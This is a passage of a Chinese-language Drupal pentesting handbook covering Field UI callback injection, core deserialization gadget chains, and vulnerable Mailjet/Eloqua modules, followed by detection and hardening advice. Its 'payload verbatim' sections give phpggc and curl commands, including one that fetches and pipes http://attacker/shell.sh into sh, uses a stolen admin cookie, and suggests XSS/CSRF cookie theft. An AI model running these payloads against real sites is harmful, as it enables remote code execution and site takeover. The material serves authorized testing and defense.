- `system.file.yml` 与字段配置的导入必须通过校验；配置名、schema 或哈希不匹配会导致导入失败，`allow_insecure_uploads` 或 `file_extensions` 不会生效。
- 上传依赖 Add Document 表单与允许的扩展名；`htaccess` 未加入白名单时上传会被拒绝。
- `.htaccess` 能否生效取决于 Apache：需要读取该目录的 `.htaccess`、允许相应指令，并且 PHP 以 mod_php 方式运行。片段按 `mod_php`、`mod_php7`、`mod_php5` 编写；使用其他 PHP 运行方式（例如 FPM）时需要另行验证 handler 是否按同样方式生效。
- 文件目录必须可写；日期 token 决定落盘子目录，权限和 SELinux 等限制可能导致写入失败。
- 日志规避只改变请求外观，不隐藏响应大小、cookie 异常或文件系统变化；检测时应结合文件完整性、访问日志与 cookie 特征。
- 清理时应删除上传的 `.htaccess` 与 `LICENSE.txt`，并恢复 `allow_insecure_uploads` 与 `file_extensions` 的原值；仅删除 webshell 不会撤销配置修改。

---

# 0x09 核心原语与利用链：Field UI 回调与反序列化

## 9.1 Field UI render-array callback injection

### 9.1.1 机制

Drupal 11.4.9（受影响版本之一）的 `FieldUiTable::tablePreRender()` 会把行内 `#region_callback` 指定的 PHP callable 当作函数调用，并把整行数组按引用传入 [11.4.9 FieldUiTable.php](https://github.com/drupal/drupal/blob/11.4.9/core/modules/field_ui/src/Element/FieldUiTable.php)。这是数据到代码的边界，但核心 Manage Display 表单使用固定回调且仅管理员可达；要让不可信数据到达该键，需要贡献或自定义模块提供单独入口 [SA-CORE-2026-014](https://www.drupal.org/sa-core-2026-014) [Fortbridge 研究](https://fortbridge.co.uk/research/cve-2026-108097-deep-dive-turning-a-drupal-field-ui-callback-into-rce/)。Drupal 11.4.10 改为读取 `$row['region']['#value']`，对已定义 region 做校验，非法值回退到有效 region，不再调用回调 [11.4.10 FieldUiTable.php](https://github.com/drupal/drupal/blob/11.4.10/core/modules/field_ui/src/Element/FieldUiTable.php)。

### 9.1.2 怎么用

评估已授权的安装时，追踪构造 `field_ui_table` 行的模块，确认请求或提交数据能否设置 `#region_callback` [Fortbridge 研究](https://fortbridge.co.uk/research/cve-2026-108097-deep-dive-turning-a-drupal-field-ui-callback-into-rce/)。callable 接收一个数组参数；只接受字符串的函数不能直接替代，研究在该情况下观察到 `TypeError` [Fortbridge 研究](https://fortbridge.co.uk/research/cve-2026-108097-deep-dive-turning-a-drupal-field-ui-callback-into-rce/)。公开的 HTTP 演示使用合成的 writer 模块，而不是已确认的公开贡献模块入口 [Fortbridge 研究](https://fortbridge.co.uk/research/cve-2026-108097-deep-dive-turning-a-drupal-field-ui-callback-into-rce/) [Fortbridge 证据包](https://github.com/fortbridge/cve-2026-108097-research)。

这与通过 `.htaccess` 让上传文件被当作 PHP 执行是不同层次的技术，后者参见 [Apache 专题](../../Web%20Servers%20%26%20Middleware/Apache/README.md)；不要因为能控制回调就假设能执行 PHP。

### 9.1.3 条件与失败场景

- 受影响版本为 Drupal 核心 8.9.0–10.6.18、11.0.0–11.3.18、11.4.0–11.4.9（12.0.0-alpha1–beta1）；修复版本为 10.6.19、11.3.19、11.4.10、12.0.0-beta2。11.4.10 改为读取 `$row['region']['#value']` 并校验 region，不再调用回调。
- 核心 Manage Display 表单是管理员限定且使用固定回调；没有贡献/自定义模块入口时不可利用。公告指出存在多个贡献模块利用路径，至少一条已知路径无需认证。
- callable 必须接受一个数组参数；只接受字符串的函数会因传入数组而触发 `TypeError`。
- 公开研究复核后指出，唯一曾使用该模式的公开贡献模块是 Entity List（已在 SA-CONTRIB-2026-218 修复）；Fortbridge 的 HTTP 演示基于合成 writer 模块。
- 无法立即升级时，可卸载 core Field UI 模块（`field_ui`）临时缓解。
- 只在已授权的安装上评估；回调控制本身不等于 PHP 执行。

## 9.2 Drupal core gadget chain（SA-CORE-2024-007 / SA-CORE-2024-008）

### 9.2.1 机制

2024-11-20 发布的两条公告（CVE-2024-55637 与 CVE-2024-55638）描述了 Drupal 核心中的 PHP 对象 gadget chain，覆盖 7.0–7.101（仅 SA-CORE-2024-008）、8.0.0–10.2.10（含 8.x 与 9.x）、10.3.0–10.3.8、11.0.0–11.0.7（仅 SA-CORE-2024-007）。它们不能直接利用，但一旦任意贡献/自定义模块对用户输入执行 `unserialize()`，攻击者就获得现成利用链 [SA-CORE-2024-007](https://www.drupal.org/sa-core-2024-007) [SA-CORE-2024-008](https://www.drupal.org/sa-core-2024-008)。

### 9.2.2 怎么用（payload 原样）

1. **寻找 unserialize sink**（贡献模块或自定义代码）。在代码库中搜索 `unserialize(` 或 `Drupal\Component\Serialization\PhpSerialize::decode`，重点看接受 POST/JSON 或配置导入的端点。
2. **生成 payload**，使用与 gadget chain 匹配的脆弱类路径。源文称 SA-CORE-2024-008 之后公开链已加入常见 payload 生成器；截至审计时，上游 PHPGGC master 只列出 `drupal/rce1`（Drupal9，8.9.6–9.5.10），`drupal/rce2` 只出现在未合并的 PR #223 中。运行前先确认所用版本包含该链：

```bash
./phpggc drupal/rce2 system 'id' > payload.ser
```

> [!WARNING]
> 上游 PHPGGC master 未合并 `drupal/rce2`；运行前用 `./phpggc -l | grep -i drupal` 确认链名，找不到就改用目标版本对应的链。

3. **投递序列化数据**到 sink（例如会被反序列化的参数）。表单编码请求体示例：

```bash
curl -X POST https://target/admin/config/some/module \
     -d "serialized_setting=$(cat payload.ser)"
```

4. **触发析构**（通常发生在请求结束时）并执行命令。

### 9.2.3 条件与失败场景

- gadget 只在修复版本之前有效：10.2.11、10.3.9、11.0.8（11.0.x）、7.102（Drupal 7）。通过 `/core/lib/Drupal.php` 或 `CHANGELOG.txt` 核对目标版本。
- 8.x/9.x 已 EOL，修复路径是升级到 10.2.11+；Drupal 7 只受 SA-CORE-2024-008 影响，SA-CORE-2024-007 明确「Drupal 7 is not affected」[SA-CORE-2024-007](https://www.drupal.org/sa-core-2024-007) [SA-CORE-2024-008](https://www.drupal.org/sa-core-2024-008)。
- 核心本身不可直接利用；必须先找到一个对用户输入执行 `unserialize()` 的贡献/自定义模块 sink。
- PHPGGC 需要包含该链的版本；上游 master 只有 `drupal/rce1`，`drupal/rce2` 见未合并的 PR #223，运行前用 `./phpggc -l` 确认。
- 第三方数据库驱动可能需要额外加固；关注跳过安全更新窗口的部署。
- 析构时机可能随请求生命周期变化，命令执行不一定在响应中回显。

## 9.3 贡献模块不安全反序列化 sink

### 9.3.1 机制

2024 年末修复了一些贡献模块的不安全 `unserialize()` 路径；站点若缺少更新，这些模块可能提供核心 gadget chain 所需的 sink：

- **Mailjet**（<4.0.1，CVE-2024-13296）：拥有 `administer mailjet module` 权限的用户可控数据被传入 `unserialize()`，与核心 gadget 链结合时形成 **PHP Object Injection → RCE** [SA-CONTRIB-2024-062](https://www.drupal.org/sa-contrib-2024-062)。
- **Eloqua**（7.x-1.x < 1.15，CVE-2024-13297）：类似的不安全 `unserialize()`，拥有 `access administration pages` 权限的用户可达 [SA-CONTRIB-2024-063](https://www.drupal.org/sa-contrib-2024-063)。

### 9.3.2 怎么用（payload 原样）

认证测试思路：

链名与 PHPGGC 版本的注意事项同 9.2.2；确认 `phpggc -l` 含 `drupal/rce2` 再运行。

```bash
phpggc drupal/rce2 system 'bash -c "curl http://attacker/shell.sh|sh"' > p.ser
curl -b session=ADMINCOOKIE \
     -F "import=@p.ser" https://target/admin/config/eloqua/import
```

如果模块反序列化上传的数据，gadget chain 会产生 RCE。结合 XSS/CSRF 窃取管理员 cookie，可组成完整攻击链。

### 9.3.3 条件与失败场景

- 需要目标模块版本落在受影响范围：Mailjet <4.0.1、Eloqua 7.x-1.x < 1.15。
- Mailjet 路径要求 `administer mailjet module` 权限；Eloqua 路径要求 `access administration pages` 权限。
- 示例端点与字段名是模块特定的，实际路由和参数需按目标模块代码确认。
- 只有模块确实对上传数据执行 `unserialize()` 时 sink 才成立；版本符合但代码路径不可达时无效。
- 与 XSS/CSRF 组合时受 cookie 属性、CSRF token 和浏览器策略影响。
- 通用反序列化机制参见 [Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md)。

---

# 0x0A 防御与工具

## A.1 检测

| 检测点 | 方法 | 说明 |
|---|---|---|
| 指纹与版本 | 检查 meta、`/CHANGELOG.txt`、`/node/<id>`；用 droopescan 交叉验证 | droopescan 结果需人工复核，内容过滤会造成误报 |
| 配置同步暴露 | 监控对 `/config/sync/*.yml`、`/core/core.services.yml` 的 Web 请求 | 正常部署不应从 Web 读取 sync 目录 |
| JSON:API 注入 | 审计 `filter[...][condition][value][...]` 数组键中的 SQL 语法；关注 PostgreSQL 站点的异常响应 | 用真/假条件对照响应体，不只看状态码 |
| oEmbed SSRF | 监控服务器向外部 discovery/callback URL 的出站请求；检查 `media_oembed_discovery_trusted_host_patterns` | 普通 `providers.json` provider 不构成该路径 |
| 批量操作越权 | 审计低权限账号的 Publish / Unpublish / Promote / Sticky / Unsticky / Remove from front page 批量动作与节点状态变化 | 用独立读取验证，动作可见性不是证据 |
| 配置同步 webshell | 监控 `sites/default/files/` 下新增的 `.htaccess`、异常 `LICENSE.txt`；关注携带大 Cookie 的 `.txt` GET | 日志中的请求外观可能只是普通文本 GET |
| 反序列化 | 在代码库搜索 `unserialize(` 与 `PhpSerialize::decode`；监控 POST/JSON 与配置导入中的序列化数据 | 核心 gadget chain 需要模块 sink 才能落地 |
| Field UI 回调 | 审计构造 `field_ui_table` 行的模块，检查 `#region_callback` 的数据来源 | 11.4.10 改为校验 region；核心表单管理员限定 |

## A.2 加固

- 保持 Drupal 核心更新，应用安全公告；gadget chain 的修复版本为 10.2.11 / 10.3.9 / 11.0.8 / 7.102，Field UI 升级到 10.6.19 / 11.3.19 / 11.4.10（或 12.0.0-beta2），无法升级时卸载 `field_ui`。
- 不需要 JSON:API 时关闭或限制访问；PostgreSQL 站点优先排查 filter 数组键注入。
- oEmbed 使用 URL discovery 时配置 `media_oembed_discovery_trusted_host_patterns`，并限制 Remote video 的创建/编辑权限。
- 批量操作升级到要求 Administer content 的版本；对低权限角色收紧 `/admin/content` 与 Views 批量动作。
- 配置同步目录放在 Web 根之外，限制单条导出/导入的访问权限；不要把 sync 目录暴露给 Web。
- 保持 `allow_insecure_uploads` 为 `false`，不要把 `htaccess` 加入允许扩展名；文件目录禁止 PHP 执行，并禁止 `.htaccess` 覆盖。
- 不启用 PHP Filter；只从可信来源安装模块，限制 `/admin/modules/install`；现代 Drupal 不应允许仅通过 Web 安装模块。
- 不对用户输入执行 `unserialize()`；升级 Mailjet 与 Eloqua 到修复版本。
- 收紧 `settings.php` 权限；怀疑泄露时轮换数据库凭据，并检查用户表与备份。

## A.3 工具

- **droopescan**：指纹识别 CMS 版本、插件和主题；扫描命令见 2.1，结果需人工复核 [droopescan](https://github.com/SamJoan/droopescan)。
- **Drupalwned**：把 XSS 升级为管理员创建、模板上传或 RCE；文档目标是 Drupal 7.x–10.x [Drupalwned](https://github.com/nowak0x01/Drupalwned)。
- **phpggc**：生成 Drupal 核心 gadget chain payload；上游 master 只有 `drupal/rce1`，`drupal/rce2` 见 PR #223（未合并），使用前用 `phpggc -l` 确认链名与版本。
- **curl**：用于指纹、版本、JSON:API、配置同步文件、settings.php 与 webshell 请求示例。
- **Burp Suite**：拦截 Add Document 的 multipart 上传、观察 JSON:API 响应差异与 webshell 请求。

## 参考资料

- [Elevating Low Vulnerabilities to Critical in CMSs and E-Commerce Platforms](https://nowak0x01.github.io/papers/76bc0832a8f682a7e0ed921627f85d1d.html) — nowak0x01 论文
- [Concept: Content Entities and Fields](https://www.drupal.org/docs/user_guide/en/planning-data-types.html) — Drupal User Guide
- [Concept: Paths, Aliases, and URLs](https://www.drupal.org/docs/user_guide/en/content-paths.html) — Drupal User Guide（链-26）
- [Concept: Users, Roles, and Permissions](https://www.drupal.org/docs/user_guide/en/user-concept.html) — Drupal User Guide
- [SamJoan/droopescan](https://github.com/SamJoan/droopescan) — 工具仓库
- [Intigriti on X — Dump information on all installed Drupal modules](https://twitter.com/intigriti/status/1439192489093644292)（2021-09-18）
- [nowak0x01/Drupalwned](https://github.com/nowak0x01/Drupalwned) — 工具仓库
- [SA-CORE-2026-004 — Drupal core: Highly critical SQL injection (CVE-2026-9082)](https://www.drupal.org/sa-core-2026-004)
- [F5 Labs — Drupal Core CVE-2026-9082 Active Exploitation Confirmed Within Days of Disclosure](https://www.f5.com/labs/articles/drupal-core-cve-2026-9082-active-exploitation-confirmed-within-days-of-disclosure)
- [SA-CORE-2026-008 — Drupal core: Moderately critical SSRF (CVE-2026-55807)](https://www.drupal.org/sa-core-2026-008)
- [SA-CORE-2025-002 — Drupal core: Moderately critical access bypass (CVE-2025-31673)](https://www.drupal.org/sa-core-2025-002)
- [Drupal issue #3589392 — Media oembed URL discovery doesn't work without a matching provider](https://www.drupal.org/project/drupal/issues/3589392)
- [php 8.x-1.1 release (supports Drupal 8/9)](https://www.drupal.org/project/php/releases/8.x-1.1)
- [Cloudflare Turnstile module](https://www.drupal.org/project/turnstile)
- [Coiffeur (@Coiffeur0x90) on X](https://twitter.com/Coiffeur0x90)
- [drupal/core/LICENSE.txt at 11.x](https://github.com/drupal/drupal/blob/11.x/core/LICENSE.txt)
- [B19: How to backdoor Drupal (new versions) like a bro](https://therealcoiffeur.com/b19.html)（[PDF 镜像](https://github.com/therealcoiffeur/Blogposts/blob/main/Websites/therealcoiffeur.com/2024-05-01_B19.pdf)）
- [SA-CORE-2024-007 — Drupal core: Moderately critical gadget chain (CVE-2024-55637)](https://www.drupal.org/sa-core-2024-007)
- [SA-CORE-2024-008 — Drupal core: Moderately critical gadget chain (CVE-2024-55638)](https://www.drupal.org/sa-core-2024-008)
- [SA-CONTRIB-2024-062 — Mailjet: Arbitrary PHP code execution (CVE-2024-13296)](https://www.drupal.org/sa-contrib-2024-062)
- [SA-CONTRIB-2024-063 — Eloqua: Arbitrary PHP code execution (CVE-2024-13297)](https://www.drupal.org/sa-contrib-2024-063)
- [SA-CORE-2026-014 — Drupal core: Critical RCE, Field UI (CVE-2026-108097)](https://www.drupal.org/sa-core-2026-014)
- [Drupal 11.4.9 FieldUiTable.php source](https://github.com/drupal/drupal/blob/11.4.9/core/modules/field_ui/src/Element/FieldUiTable.php)
- [Drupal 11.4.10 FieldUiTable.php source](https://github.com/drupal/drupal/blob/11.4.10/core/modules/field_ui/src/Element/FieldUiTable.php)
- [Fortbridge — CVE-2026-108097 Deep Dive: Turning a Drupal Field UI Callback Into RCE](https://fortbridge.co.uk/research/cve-2026-108097-deep-dive-turning-a-drupal-field-ui-callback-into-rce/)
- [fortbridge/cve-2026-108097-research — evidence pack](https://github.com/fortbridge/cve-2026-108097-research)